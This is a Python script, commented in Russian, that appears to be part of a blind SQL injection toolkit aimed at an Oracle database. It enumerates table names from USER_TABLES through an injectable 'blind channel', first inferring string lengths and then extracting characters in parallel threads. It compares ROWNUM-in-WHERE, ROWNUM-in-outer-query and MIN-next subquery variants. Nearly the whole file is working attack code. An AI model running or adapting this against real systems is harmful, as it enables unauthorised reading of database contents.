"""Проверка способов читать словарь USER_TABLES через слепой канал F-14.

Варианты различаются тем, где стоит ROWNUM: прямо в WHERE того же запроса
или во внешнем блоке над отфильтрованным набором. От этого зависит, к какой
строке словаря обращается скалярный подзапрос.
"""
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from inventory import GATE, ascii_char_at, count_of  # noqa: E402


def read(inner, maxlen=26, workers=12):
    """Строка из скалярного выражения: длина, затем символы параллельно."""
    length = count_of('LENGTH(%s)' % inner, 0, maxlen)
    if length >= maxlen:
        length = maxlen
    if length == 0:
        return ''

    def at(p):
        GATE.wait()
        return p, ascii_char_at(inner, p)

    with ThreadPoolExecutor(max_workers=workers) as pool:
        chars = dict(pool.map(at, range(1, length + 1)))
    out = ''
    for p in range(1, length + 1):
        ch = chars.get(p)
        if ch is None:
            break
        out += ch
    return out


VARIANTS = {
    'rownum-where': '(SELECT TABLE_NAME FROM USER_TABLES WHERE ROWNUM=%d)',
    'rownum-outer': '(SELECT TABLE_NAME FROM (SELECT TABLE_NAME FROM USER_TABLES) WHERE ROWNUM=%d)',
    'min-next': "(SELECT MIN(TABLE_NAME) FROM USER_TABLES WHERE TABLE_NAME BETWEEN '%s' AND '~' AND TABLE_NAME NOT LIKE '%s')",
}


def main():
    rows = [int(x) for x in sys.argv[1:]] or [1, 2, 3]
    for key, tpl in VARIANTS.items():
        if key == 'min-next':
            prev = ''
            for _ in rows:
                name = read(tpl % (prev, prev))
                print('%-12s MIN после %-14s -> %r' % (key, prev or '∅', name), flush=True)
                if not name:
                    break
                prev = name
            continue
        for n in rows:
            name = read(tpl % n)
            print('%-12s ROWNUM=%-3d -> %r' % (key, n, name), flush=True)


if __name__ == '__main__':
    main()
